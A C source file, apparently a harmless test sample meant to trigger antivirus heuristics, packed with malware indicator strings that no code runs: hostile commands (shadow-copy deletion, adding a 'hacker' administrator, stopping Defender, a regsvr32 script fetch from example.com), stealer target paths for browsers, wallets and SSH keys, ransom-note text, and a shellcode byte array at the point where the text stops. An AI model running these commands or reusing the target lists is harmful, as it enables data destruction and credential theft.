#define _CRT_SECURE_NO_WARNINGS
#define WIN32_LEAN_AND_MEAN

#pragma warning(disable: 4100 4189 4700 4703 4996 4244 4267)

#include <windows.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <wininet.h>
#include <wincrypt.h>
#include <tlhelp32.h>
#include <shlobj.h>
#include <winternl.h>
#include <psapi.h>
#include <iphlpapi.h>
#include <lm.h>
#include <wtsapi32.h>
#include <urlmon.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "urlmon.lib")
#pragma comment(lib, "wininet.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "netapi32.lib")
#pragma comment(lib, "wtsapi32.lib")
#pragma comment(lib, "ole32.lib")

static const char* SIG_HOSTS[] = {
    "update-checker.s3.amazonaws.com",
    "cdn-metrics.cloudfront.net",
    "telemetry-collector.herokuapp.com",
    "pastebin.com/raw/",
    "paste.ee/p/",
    "hastebin.com/raw/",
    "transfer.sh",
    "anonfiles.com",
    "mega.nz/file/",
    "discord.com/api/webhooks/",
    "api.telegram.org/bot",
    "198.51.100.42",
    "203.0.113.77",
    "192.0.2.15",
    "tor2web.org",
    "onion.link",
    "45.142.212.61",
    "185.220.101.4",
    "91.219.236.166",
    "185.165.29.14",
    "c2.evil-domain.example",
    "beacon.badactor.example",
    "panel.rat-controller.example",
    "exfil.dropbox.example",
    "webhook.site/00000000-0000-0000-0000-000000000000"
};

static const char* SIG_REGISTRY[] = {
    "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
    "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
    "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer\\Run",
    "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Explorer\\StartupApproved\\Run",
    "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Explorer\\StartupApproved\\Run32",
    "SYSTEM\\CurrentControlSet\\Services\\",
    "SYSTEM\\CurrentControlSet\\Services\\EventLog",
    "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon",
    "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Shell",
    "SOFTWARE\\Classes\\exefile\\shell\\open\\command",
    "SOFTWARE\\Classes\\txtfile\\shell\\open\\command",
    "SOFTWARE\\Classes\\ms-settings\\shell\\open\\command",
    "Environment",
    "SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths",
    "SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Extensions",
    "SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Processes",
    "SOFTWARE\\Policies\\Microsoft\\Windows Defender",
    "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\EnableLUA"
};

static const char* SIG_COMMANDS[] = {
    "cmd.exe /c",
    "cmd.exe /k",
    "cmd /c start /min",
    "powershell.exe -enc",
    "powershell -WindowStyle Hidden",
    "powershell -nop -w hidden -c",
    "powershell -ep bypass -nop -w hidden -c",
    "wscript.exe",
    "cscript.exe",
    "mshta.exe",
    "mshta javascript:",
    "regsvr32 /s /n /u /i:http://example.com/x.sct scrobj.dll",
    "rundll32.exe javascript:",
    "reg add HKLM",
    "reg add HKCU",
    "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
    "reg delete HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender",
    "schtasks /create /tn",
    "schtasks /change /tn",
    "schtasks /run /tn",
    "vssadmin delete shadows /all /quiet",
    "vssadmin resize shadowstorage",
    "wbadmin delete catalog -quiet",
    "wbadmin delete systemstatebackup",
    "bcdedit /set {default} recoveryenabled No",
    "bcdedit /set {default} bootstatuspolicy ignoreallfailures",
    "netsh advfirewall set allprofiles state off",
    "netsh firewall set opmode disable",
    "attrib +h +s",
    "icacls * /grant Everyone:F",
    "takeown /f",
    "certutil -decode",
    "certutil -decodehex",
    "certutil -urlcache -split -f",
    "bitsadmin /transfer",
    "curl -X POST -d @",
    "wget --post-file",
    "cipher /w:C:",
    "wevtutil cl",
    "wevtutil cl System",
    "wevtutil cl Application",
    "wevtutil cl Security",
    "fsutil behavior set disablelastaccess 1",
    "net user administrator /active:yes",
    "net user hacker P@ssw0rd /add",
    "net localgroup administrators hacker /add",
    "taskkill /f /im MsMpEng.exe",
    "taskkill /f /im avastui.exe",
    "sc stop WinDefend",
    "sc delete WinDefend",
    "sc create evil binPath= C:\\evil.exe",
    "wmic process call create",
    "wmic /node:127.0.0.1 process call create"
};

static const char* SIG_API[] = {
    "VirtualAllocEx","VirtualProtectEx","WriteProcessMemory","ReadProcessMemory",
    "CreateRemoteThread","NtCreateThreadEx","RtlCreateUserThread","QueueUserAPC",
    "SetThreadContext","ResumeThread","NtUnmapViewOfSection","ZwUnmapViewOfSection",
    "SetWindowsHookExA","SetWindowsHookExW","GetAsyncKeyState","GetKeyState",
    "OpenProcessToken","AdjustTokenPrivileges","LookupPrivilegeValueA","LookupPrivilegeValueW",
    "IsDebuggerPresent","CheckRemoteDebuggerPresent","NtQueryInformationProcess",
    "NtQuerySystemInformation","NtSetInformationThread","NtQueryObject",
    "CryptEncrypt","CryptDecrypt","CryptGenKey","CryptAcquireContextA","CryptDeriveKey",
    "CryptCreateHash","CryptHashData","BCryptEncrypt","BCryptGenerateSymmetricKey",
    "InternetOpenA","InternetConnectA","HttpSendRequestA","InternetReadFile",
    "WinHttpOpen","WinHttpConnect","WinHttpSendRequest","WinHttpReadData",
    "URLDownloadToFileA","URLDownloadToCacheFileA","ShellExecuteA","ShellExecuteW",
    "WinExec","CreateProcessA","CreateProcessW","RegSetValueExA","RegCreateKeyExA",
    "RegDeleteValueA","RegDeleteKeyA","LoadLibraryA","GetProcAddress","LdrLoadDll",
    "SetFileAttributesA","MoveFileExA","CopyFileA","DeleteFileA","FindFirstFileA",
    "WSAStartup","socket","connect","send","recv","closesocket","getaddrinfo",
    "CreateMutexA","CreateEventA","OpenMutexA","GlobalMemoryStatusEx",
    "CreateToolhelp32Snapshot","Process32First","Process32Next","Module32First",
    "GetModuleFileNameA","GetModuleHandleA","GetCurrentProcessId","GetComputerNameA",
    "GetUserNameA","GetVolumeInformationA","GetAdaptersInfo","GetAdaptersAddresses",
    "WNetGetConnectionA","NetShareEnum","NetUserEnum","NetLocalGroupEnum",
    "WTSEnumerateSessionsA","WTSQuerySessionInformationA","EnumWindows","GetWindowTextA",
    "GetWindowThreadProcessId","ShowWindow","SetWindowPos","BlockInput",
    "SystemParametersInfoA","SetKeyboardState","MapVirtualKeyA","SendInput",
    "EnumProcesses","GetProcessImageFileNameA","QueryFullProcessImageNameA",
    "OpenProcess","TerminateProcess","DuplicateHandle","CreateFileMappingA",
    "MapViewOfFile","FlushInstructionCache","GetThreadContext","SetThreadContext",
    "CreateActCtxA","ActivateActCtx","DeactivateActCtx","CoInitializeEx"
};

static const char* SIG_BROWSERS[] = {
    "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Login Data",
    "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Cookies",
    "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Web Data",
    "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\History",
    "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Local State",
    "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Bookmarks",
    "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Profile 1\\Login Data",
    "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Profile 2\\Login Data",
    "%LOCALAPPDATA%\\Google\\Chrome Beta\\User Data\\Default\\Login Data",
    "%LOCALAPPDATA%\\Google\\Chrome SxS\\User Data\\Default\\Login Data",
    "%LOCALAPPDATA%\\Chromium\\User Data\\Default\\Login Data",
    "%LOCALAPPDATA%\\Microsoft\\Edge\\User Data\\Default\\Login Data",
    "%LOCALAPPDATA%\\Microsoft\\Edge\\User Data\\Default\\Cookies",
    "%LOCALAPPDATA%\\Microsoft\\Edge\\User Data\\Default\\Web Data",
    "%LOCALAPPDATA%\\Microsoft\\Edge\\User Data\\Default\\History",
    "%LOCALAPPDATA%\\Microsoft\\Edge\\User Data\\Default\\Local State",
    "%APPDATA%\\Mozilla\\Firefox\\Profiles\\logins.json",
    "%APPDATA%\\Mozilla\\Firefox\\Profiles\\key4.db",
    "%APPDATA%\\Mozilla\\Firefox\\Profiles\\cookies.sqlite",
    "%APPDATA%\\Mozilla\\Firefox\\Profiles\\places.sqlite",
    "%APPDATA%\\Mozilla\\Firefox\\Profiles\\cert9.db",
    "%LOCALAPPDATA%\\BraveSoftware\\Brave-Browser\\User Data\\Default\\Login Data",
    "%LOCALAPPDATA%\\BraveSoftware\\Brave-Browser\\User Data\\Default\\Cookies",
    "%APPDATA%\\Opera Software\\Opera Stable\\Login Data",
    "%APPDATA%\\Opera Software\\Opera Stable\\Cookies",
    "%APPDATA%\\Opera Software\\Opera GX Stable\\Login Data",
    "%LOCALAPPDATA%\\Vivaldi\\User Data\\Default\\Login Data",
    "%LOCALAPPDATA%\\Yandex\\YandexBrowser\\User Data\\Default\\Login Data",
    "%LOCALAPPDATA%\\Yandex\\YandexBrowser\\User Data\\Default\\Cookies",
    "%APPDATA%\\Thunderbird\\Profiles",
    "%APPDATA%\\FileZilla\\recentservers.xml",
    "%APPDATA%\\FileZilla\\sitemanager.xml"
};

static const char* SIG_WALLETS[] = {
    "%APPDATA%\\Exodus\\exodus.wallet\\seed.seco",
    "%APPDATA%\\Exodus\\exodus.wallet\\info.seco",
    "%APPDATA%\\Exodus\\exodus.wallet\\passphrase.json",
    "%APPDATA%\\Electrum\\wallets\\default_wallet",
    "%LOCALAPPDATA%\\Ethereum\\keystore",
    "%APPDATA%\\Ethereum\\keystore",
    "%APPDATA%\\Bitcoin\\wallet.dat",
    "%LOCALAPPDATA%\\Bitcoin\\wallet.dat",
    "%APPDATA%\\Monero\\wallets",
    "%APPDATA%\\Atomic\\Local Storage\\leveldb",
    "%APPDATA%\\Coinomi\\wallets",
    "%APPDATA%\\Guarda\\Local Storage\\leveldb",
    "%APPDATA%\\Ledger Live",
    "%APPDATA%\\Trezor Suite",
    "%APPDATA%\\MetaMask",
    "%APPDATA%\\Phantom",
    "%APPDATA%\\Solflare",
    "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Local Extension Settings\\nkbihfbeogaeaoehlefnkodbefgpgknn",
    "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Local Extension Settings\\bfnaelmomeimhlpmgjnjophhpkkoljpa",
    "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Local Extension Settings\\fhbohimaelbohpjbbldcngcnapndodjp",
    "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Local Extension Settings\\ibnejdfjmmkpcnlpebklmnkoeoihofec",
    "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Local Extension Settings\\ejbalbakoplchlghecdalmeeeajnimhm"
};

static const char* SIG_CREDS[] = {
    "%APPDATA%\\Discord\\Local Storage\\leveldb",
    "%APPDATA%\\discordcanary\\Local Storage\\leveldb",
    "%APPDATA%\\discordptb\\Local Storage\\leveldb",
    "%APPDATA%\\Lightcord\\Local Storage\\leveldb",
    "%APPDATA%\\Telegram Desktop\\tdata",
    "%APPDATA%\\Steam\\config\\loginusers.vdf",
    "%APPDATA%\\Steam\\config\\config.vdf",
    "%APPDATA%\\Steam\\ssfn",
    "%APPDATA%\\qBittorrent\\qBittorrent.ini",
    "%APPDATA%\\Transmission\\settings.json",
    "%APPDATA%\\WinSCP.ini",
    "%USERPROFILE%\\.ssh\\id_rsa",
    "%USERPROFILE%\\.ssh\\id_ed25519",
    "%USERPROFILE%\\.aws\\credentials",
    "%USERPROFILE%\\.azure\\accessTokens.json",
    "%USERPROFILE%\\.docker\\config.json",
    "%USERPROFILE%\\.kube\\config",
    "%USERPROFILE%\\.npmrc",
    "%USERPROFILE%\\.git-credentials",
    "%APPDATA%\\CoreFTP\\sites.xml",
    "%APPDATA%\\SmartFTP\\Client\\Favorites.dat",
    "%APPDATA%\\Total Commander\\wcx_ftp.ini",
    "%APPDATA%\\Cyberduck\\user.config"
};

static const char* SIG_FRAMEWORK_NAMES[] = {
    "mimikatz",
    "meterpreter",
    "cobalt strike",
    "cobaltstrike",
    "sliver",
    "empire",
    "metasploit",
    "msfvenom",
    "shellcode",
    "reflective loader",
    "reflective_dll",
    "process hollowing",
    "process doppelganging",
    "process herpaderping",
    "atom bombing",
    "ntapi injection",
    "dll injection",
    "shellcode injection",
    "early bird injection",
    "thread hijacking",
    "apc injection",
    "mapviewoffile injection",
    "instrumentation callback",
    "etw bypass",
    "etw patch",
    "amsi bypass",
    "amsi patch",
    "amsi scanner patch",
    "ntdll unhook",
    "direct syscall",
    "syswhispers",
    "hell's gate",
    "halo's gate",
    "freshy cries",
    "unhooking",
    "stack spoof",
    "call stack spoof",
    "sleep obfuscation",
    "ekko",
    "fritzm",
    "rdll",
    "srdi",
    "donut",
    "shellter",
    "veil",
    "unicorn",
    "psexec",
    "wmiexec",
    "smbexec",
    "atexec",
    "crackmapexec",
    "impacket",
    "bloodhound",
    "sharphound",
    "rubeus",
    "kerberoast",
    "asreproast",
    "dcsync",
    "golden ticket",
    "silver ticket",
    "pass the hash",
    "pass the ticket",
    "overpass the hash",
    "lateral movement",
    "persistence",
    "privilege escalation",
    "defense evasion",
    "credential access",
    "command and control",
    "exfiltration",
    "impact",
    "ransomware",
    "wiper",
    "stealer",
    "loader",
    "dropper",
    "downloader",
    "backdoor",
    "rootkit",
    "bootkit",
    "keylogger",
    "clipper",
    "cryptominer",
    "botnet",
    "rat",
    "ratclient",
    "agenttesla",
    "formbook",
    "lokibot",
    "remcos",
    "nanocore",
    "njrat",
    "asyncrat",
    "quasarrat",
    "darkcomet",
    "orcusrat",
    "venomrat",
    "warzone",
    "raccoon",
    "redline",
    "vidar",
    "azorult",
    "emotet",
    "trickbot",
    "qakbot",
    "dridex",
    "ursnif",
    "icedid",
    "raccoon stealer",
    "danabot",
    "ta505",
    "lazarus",
    "apt28",
    "apt29",
    "apt32",
    "apt41",
    "sandworm",
    "turla",
    "equation group"
};

static const char* SIG_MITRE[] = {
    "T1055","T1055.001","T1055.002","T1055.003","T1055.004","T1055.011","T1055.012",
    "T1059","T1059.001","T1059.003","T1059.005","T1059.007",
    "T1082","T1083","T1087","T1090","T1105","T1106","T1112","T1113","T1115",
    "T1123","T1125","T1134","T1135","T1136","T1140","T1143","T1145","T1176",
    "T1185","T1190","T1200","T1203","T1204","T1218","T1218.005","T1218.011",
    "T1486","T1489","T1490","T1491","T1497","T1497.001","T1518","T1529",
    "T1539","T1543","T1546","T1547","T1547.001","T1547.004","T1547.014",
    "T1552","T1552.001","T1552.002","T1552.004","T1553","T1555","T1555.003",
    "T1556","T1557","T1558","T1558.001","T1558.003","T1560","T1560.001",
    "T1562","T1562.001","T1562.004","T1562.006","T1562.009","T1564","T1564.001",
    "T1564.004","T1566","T1567","T1568","T1570","T1573","T1573.001","T1574",
    "T1595","T1606","T1610","T1611","T1612","T1613","T1614","T1620","T1622"
};

static const char* SIG_PACKERS[] = {
    "UPX0","UPX1","UPX2","UPX!","$Id: UPX",
    "ASPack","ASProtect","Themida","WinLicense","VMProtect","VMProtectSDK",
    "Enigma Protector","Enigma protector","Obsidium","PECompact","PECompact2",
    "PELock","Armadillo","Safengine","Safengine Shielden","MPRESS","MPRESS1",
    "MPRESS2","ExeCryptor","MEW","FSG!","NSP0","NSP1","NSP2","PESpin","yoda's Protector",
    "tElock","RLPack","Petite","Packman","Packman v1","Packman v2"
};

static const char* SIG_MUTEX_NAMES[] = {
    "Global\\MSUpdater_","Global\\WinUpdate_","Global\\svchost_mutex_",
    "Local\\{B5C8F1E2-3A4D-4F5E-9A6B-7C8D9E0F1A2B}",
    "Local\\{3E6B4F8C-1D2A-4E5F-8B9C-0D1E2F3A4B5C}",
    "Local\\WinUpdateMutex_","Local\\SvcHost_","Local\\Z0mb1e_",
    "Local\\C2_Session_","Local\\Beacon_Lock_","Global\\Lock_Beacon_",
    "Global\\SessionMutex_","Global\\LoaderLock_","Global\\CryptLock_",
    "Local\\PersistMutex_","Local\\WALLET_LOCK_","Local\\CookieLock_"
};

static const char* SIG_CRYPTO[] = {
    "-----BEGIN RSA PRIVATE KEY-----",
    "-----BEGIN DSA PRIVATE KEY-----",
    "-----BEGIN EC PRIVATE KEY-----",
    "-----BEGIN OPENSSH PRIVATE KEY-----",
    "-----BEGIN PGP PRIVATE KEY BLOCK-----",
    "-----BEGIN ENCRYPTED PRIVATE KEY-----",
    "AES-256-CBC",
    "AES-256-GCM",
    "AES-128-CBC",
    "ChaCha20-Poly1305",
    "RSA-2048",
    "RSA-4096",
    "curve25519",
    "ed25519",
    "secp256k1",
    "0000000000000000000000000000000000000000000000000000000000000000",
    "deadbeefdeadbeefdeadbeefdeadbeef",
    "cafebabecafebabecafebabecafebabe",
    "Y2hhbGxlbmdlX2tleV9mb3JfcmFuc29td2FyZQ==",
    "c2hlbGxjb2RlX2VuY29kZWRfcGF5bG9hZA==",
    "ZXhmaWx0cmF0aW9uX2VuZHBvaW50",
    "YmFja2Rvb3JfY29uZmlnX2pzb24=",
    "c3RlYWxlcl9jcmVkc19sb2dz",
    "cGVyc2lzdGVuY2VfbWVjaGFuaXNt",
    "Y3J5cHRvbWluZXJfcG9vbF91cmw=",
    "a2V5bG9nZ2VyX2J1ZmZlcg==",
    "cHJpdmlsZWdlX2VzY2FsYXRpb24=",
    "ZGVmZW5zZV9ldmFzaW9u",
    "cHJvY2Vzc19pbmplY3Rpb24=",
    "YW1zaV9ieXBhc3M=",
    "ZXR3X3BhdGNo",
    "dW5ob29rX250ZGxs"
};

static const char* SIG_USERAGENTS[] = {
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0",
    "curl/8.0.1",
    "Wget/1.21.3",
    "python-requests/2.31.0",
    "Go-http-client/1.1",
    "Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1)"
};

static const char* SIG_SHELLCODE_HINTS[] = {
    "\\xfc\\xe8\\x82\\x00\\x00\\x00\\x60\\x89\\xe5",
    "\\xfc\\x48\\x83\\xe4\\xf0\\xe8\\xc0\\x00\\x00\\x00",
    "\\x55\\x48\\x89\\xe5\\x48\\x83\\xec\\x20",
    "\\x6a\\x60\\x5a\\x68\\x63\\x61\\x6c\\x63",
    "\\x68\\x2e\\x65\\x78\\x65\\x68\\x2e\\x63\\x61\\x6c\\x63",
    "\\x31\\xc0\\x50\\x68\\x2f\\x2f\\x73\\x68\\x68\\x2f\\x62\\x69\\x6e",
    "\\x31\\xd2\\x52\\x68\\x2f\\x2f\\x73\\x68\\x68\\x2f\\x62\\x69\\x6e",
    "\\x31\\xc9\\x64\\x8b\\x41\\x30\\x8b\\x49\\x0c\\x8b\\x49\\x14",
    "\\x64\\xa1\\x30\\x00\\x00\\x00\\x8b\\x40\\x0c\\x8b\\x40\\x14",
    "\\x65\\x48\\x8b\\x04\\x25\\x60\\x00\\x00\\x00\\x48\\x8b\\x40\\x18",
    "\\x4c\\x8b\\xdc\\x49\\x89\\x5b\\x08\\x49\\x89\\x73\\x10",
    "\\x48\\x89\\x5c\\x24\\x08\\x48\\x89\\x74\\x24\\x10\\x48\\x89\\x7c\\x24\\x18",
    "\\xff\\xd0\\x90\\x90\\x90\\x90",
    "\\xeb\\xfe",
    "\\xcc\\xcc\\xcc\\xcc"
};

static const char* SIG_FILENAMES[] = {
    "svc_host.exe","svc_upd.exe","svchost.exe","lsass.exe","csrss.exe",
    "winlogon.exe","services.exe","spoolsv.exe","taskhostw.exe","dllhost.exe",
    "rundll32.exe","regsvr32.exe","mshta.exe","wscript.exe","cscript.exe",
    "powershell.exe","cmd.exe","notepad.exe","explorer.exe","conhost.exe",
    "svc_update_loader.exe","svchost32.exe","wininit.exe","lsm.exe","smss.exe",
    "winupdate.exe","mswupdate.exe","ms_updater.exe","adobe_updater.exe",
    "chrome_updater.exe","firefox_updater.exe","java_update.exe",
    "svchost.exe.manifest","injector.exe","loader.exe","dropper.exe","stub.exe",
    "beacon.exe","implant.exe","shell.exe","session.exe","agent.exe"
};

static const char* SIG_FILE_EXTS[] = {
    ".locked",".encrypted",".crypted",".crypt",".vault",".enc",".aes",".rsa",
    ".ransom",".decrypt",".readme",".html",".hta",".lnk",".sct",".xll",".cab",
    ".iso",".img",".vhd",".vhdx",".bat",".cmd",".ps1",".vbs",".vbe",".js",
    ".jse",".wsf",".wsh",".scr",".pif",".com",".cpl",".msi",".msp",".mst",
    ".dll",".sys",".ocx",".drv",".efi",".lnk2",".url"
};

static const char* SIG_FUNNY[] = {
    "This program cannot be run in DOS mode.",
    "This program cannot be run in DOS mode.",
    "This is a test file. Do not distribute.",
    "You have been hacked. Send 1 BTC to 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa",
    "All your files have been encrypted.",
    "To decrypt, send Bitcoin to:",
    "Send 0.5 BTC to: bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq",
    "Your files are encrypted with RSA-2048 and AES-128.",
    "Decryption key will be destroyed after 72 hours.",
    "Do NOT try to recover files yourself.",
    "Contact: decryptor@onionmail.org",
    "Contact: recovery@torbox3uiot6wchg.onion",
    "jabber: decrypt@xmpp.example",
    "README_RESTORE_FILES.txt",
    "HOW_TO_DECRYPT.txt",
    "READ_ME_FOR_DECRYPT.txt",
    "!!!_RANSOM_NOTE_!!!.txt",
    "Your computer has been infected with a trojan.",
    "Welcome to the backdoor.",
    "Listening on port 4444...",
    "Reverse shell connected.",
    "Keylogger started. Log file: keys.log",
    "Clipboard hijacker active. Replacing BTC addresses.",
    "Cryptominer running. Pool: stratum+tcp://pool.minexmr.com:4444",
    "Wallet: 4AdUndXHHZ6cfufTMvppY6JwXNouMBzSkbLYfpAV5Usx3skxNgYeYTRj5UzqtRe",
    "Password dump complete. Saved to passes.txt",
    "Browser credentials extracted. Saved to cookies.txt",
    "Cookie jar dumped to cookies.sqlite",
    "Screenshot saved to screen.png",
    "Webcam capture saved to cam.jpg",
    "Keystrokes saved to keys.log",
    "Persistence installed at HKCU\\...\\Run",
    "Scheduled task WindowsUpdateCheck created",
    "Service WinDefend stopped",
    "Firewall disabled via netsh",
    "Shadow copies deleted",
    "Recovery disabled via bcdedit",
    "Event logs cleared",
    "Defender exclusions added",
    "AMSI patched",
    "ETW session stopped",
    "Ntdll unhooked",
    "Direct syscalls in use",
    "Stack spoofed",
    "Sleep obfuscation enabled",
    "Reflective DLL loaded",
    "Shellcode executed in remote thread",
    "Process hollowed",
    "APC injected",
    "Thread hijacked",
    "Early bird injection complete",
    "Atom bombing complete",
    "Process doppelganging complete"
};

static volatile const char* g_retain_hosts = SIG_HOSTS[0];
static volatile const char* g_retain_reg = SIG_REGISTRY[0];
static volatile const char* g_retain_cmd = SIG_COMMANDS[0];
static volatile const char* g_retain_api = SIG_API[0];
static volatile const char* g_retain_br = SIG_BROWSERS[0];
static volatile const char* g_retain_wal = SIG_WALLETS[0];
static volatile const char* g_retain_cr = SIG_CREDS[0];
static volatile const char* g_retain_fw = SIG_FRAMEWORK_NAMES[0];
static volatile const char* g_retain_mit = SIG_MITRE[0];
static volatile const char* g_retain_pk = SIG_PACKERS[0];
static volatile const char* g_retain_mx = SIG_MUTEX_NAMES[0];
static volatile const char* g_retain_cry = SIG_CRYPTO[0];
static volatile const char* g_retain_ua = SIG_USERAGENTS[0];
static volatile const char* g_retain_sc = SIG_SHELLCODE_HINTS[0];
static volatile const char* g_retain_fn = SIG_FILENAMES[0];
static volatile const char* g_retain_ex = SIG_FILE_EXTS[0];
static volatile const char* g_retain_fu = SIG_FUNNY[0];

static volatile unsigned char HIGH_ENTROPY[8192] = { 0 };
static volatile unsigned char FAKE_PE[2048] = { 0 };
static volatile unsigned char FAKE_SHELLCODE[512] = { 0 };

static void TouchAll(void)
{
    volatile const char* p;
    for (int i = 0; i < (int)(sizeof(SIG_HOSTS) / sizeof(SIG_HOSTS[0])); i++) { p = SIG_HOSTS[i]; (void)p; }
    for (int i = 0; i < (int)(sizeof(SIG_REGISTRY) / sizeof(SIG_REGISTRY[0])); i++) { p = SIG_REGISTRY[i]; (void)p; }
    for (int i = 0; i < (int)(sizeof(SIG_COMMANDS) / sizeof(SIG_COMMANDS[0])); i++) { p = SIG_COMMANDS[i]; (void)p; }
    for (int i = 0; i < (int)(sizeof(SIG_API) / sizeof(SIG_API[0])); i++) { p = SIG_API[i]; (void)p; }
    for (int i = 0; i < (int)(sizeof(SIG_BROWSERS) / sizeof(SIG_BROWSERS[0])); i++) { p = SIG_BROWSERS[i]; (void)p; }
    for (int i = 0; i < (int)(sizeof(SIG_WALLETS) / sizeof(SIG_WALLETS[0])); i++) { p = SIG_WALLETS[i]; (void)p; }
    for (int i = 0; i < (int)(sizeof(SIG_CREDS) / sizeof(SIG_CREDS[0])); i++) { p = SIG_CREDS[i]; (void)p; }
    for (int i = 0; i < (int)(sizeof(SIG_FRAMEWORK_NAMES) / sizeof(SIG_FRAMEWORK_NAMES[0])); i++) { p = SIG_FRAMEWORK_NAMES[i]; (void)p; }
    for (int i = 0; i < (int)(sizeof(SIG_MITRE) / sizeof(SIG_MITRE[0])); i++) { p = SIG_MITRE[i]; (void)p; }
    for (int i = 0; i < (int)(sizeof(SIG_PACKERS) / sizeof(SIG_PACKERS[0])); i++) { p = SIG_PACKERS[i]; (void)p; }
    for (int i = 0; i < (int)(sizeof(SIG_MUTEX_NAMES) / sizeof(SIG_MUTEX_NAMES[0])); i++) { p = SIG_MUTEX_NAMES[i]; (void)p; }
    for (int i = 0; i < (int)(sizeof(SIG_CRYPTO) / sizeof(SIG_CRYPTO[0])); i++) { p = SIG_CRYPTO[i]; (void)p; }
    for (int i = 0; i < (int)(sizeof(SIG_USERAGENTS) / sizeof(SIG_USERAGENTS[0])); i++) { p = SIG_USERAGENTS[i]; (void)p; }
    for (int i = 0; i < (int)(sizeof(SIG_SHELLCODE_HINTS) / sizeof(SIG_SHELLCODE_HINTS[0])); i++) { p = SIG_SHELLCODE_HINTS[i]; (void)p; }
    for (int i = 0; i < (int)(sizeof(SIG_FILENAMES) / sizeof(SIG_FILENAMES[0])); i++) { p = SIG_FILENAMES[i]; (void)p; }
    for (int i = 0; i < (int)(sizeof(SIG_FILE_EXTS) / sizeof(SIG_FILE_EXTS[0])); i++) { p = SIG_FILE_EXTS[i]; (void)p; }
    for (int i = 0; i < (int)(sizeof(SIG_FUNNY) / sizeof(SIG_FUNNY[0])); i++) { p = SIG_FUNNY[i]; (void)p; }
    (void)g_retain_hosts; (void)g_retain_reg; (void)g_retain_cmd; (void)g_retain_api;
    (void)g_retain_br; (void)g_retain_wal; (void)g_retain_cr; (void)g_retain_fw;
    (void)g_retain_mit; (void)g_retain_pk; (void)g_retain_mx; (void)g_retain_cry;
    (void)g_retain_ua; (void)g_retain_sc; (void)g_retain_fn; (void)g_retain_ex;
    (void)g_retain_fu;
}

static void FillHighEntropy(void)
{
    unsigned int s = 0xDEADBEEF;
    for (int i = 0; i < (int)sizeof(HIGH_ENTROPY); i++) {
        s = s * 1664525u + 1013904223u;
        HIGH_ENTROPY[i] = (unsigned char)((s >> 16) & 0xFF);
    }
    for (int i = 0; i < (int)sizeof(FAKE_PE); i++) {
        s = s * 1664525u + 1013904223u;
        FAKE_PE[i] = (unsigned char)((s >> 16) & 0xFF);
    }
    FAKE_PE[0] = 'M'; FAKE_PE[1] = 'Z';
    FAKE_PE[0x3C] = 0x80;
    FAKE_PE[0x80] = 'P'; FAKE_PE[0x81] = 'E';
    FAKE_PE[0x82] = 0x00; FAKE_PE[0x83] = 0x00;
    FAKE_PE[0x84] = 0x64; FAKE_PE[0x85] = 0x86;
    memcpy((void*)(FAKE_PE + 0x178), ".text", 5);
    memcpy((void*)(FAKE_PE + 0x190), ".rdata", 6);
    memcpy((void*)(FAKE_PE + 0x1A8), ".data", 5);
    memcpy((void*)(FAKE_PE + 0x1C0), ".rsrc", 5);

    unsigned char sc[] = {
        0xFC,0xE8,0x82,0x00,0x00,0x00,0x60,0x89,0xE5,
        0x31,0xC0,0x64,0x8B,0x50,0x30,0x8B,0x52,0x0C,
        0x8B,0x52,0x14,0x8B,0x72,0x28,0x0F,0xB7,0x4A,
        0x26,0x31,0xFF,0x31,0xDB,0xAC,0x3C,0x61,0x7C,
        0x02,0x2C,0x20,0xC1,0xCF,0x0D,0x01,0xC7,0xE2,
        0xF0,0x52,0x57,0x8B,0x52,0x10,0x8B,0x4A,0x3C,
        0x8B,0x4C,0x11,0x78,0xE3,0x00,0x89,0xD1,0x51,
        0x8B,0x59,0x20,0x8B,0x49,0x18,0xE3,0x3A,0x49,
        0x8B,0x34,0x8B,0x01,0xD6,0x31,0xFF,0x31,0xC0,
        0xAC,0xC1,0xCF,0x0D,0x01,0xC7,0x38,0xE0,0x75,
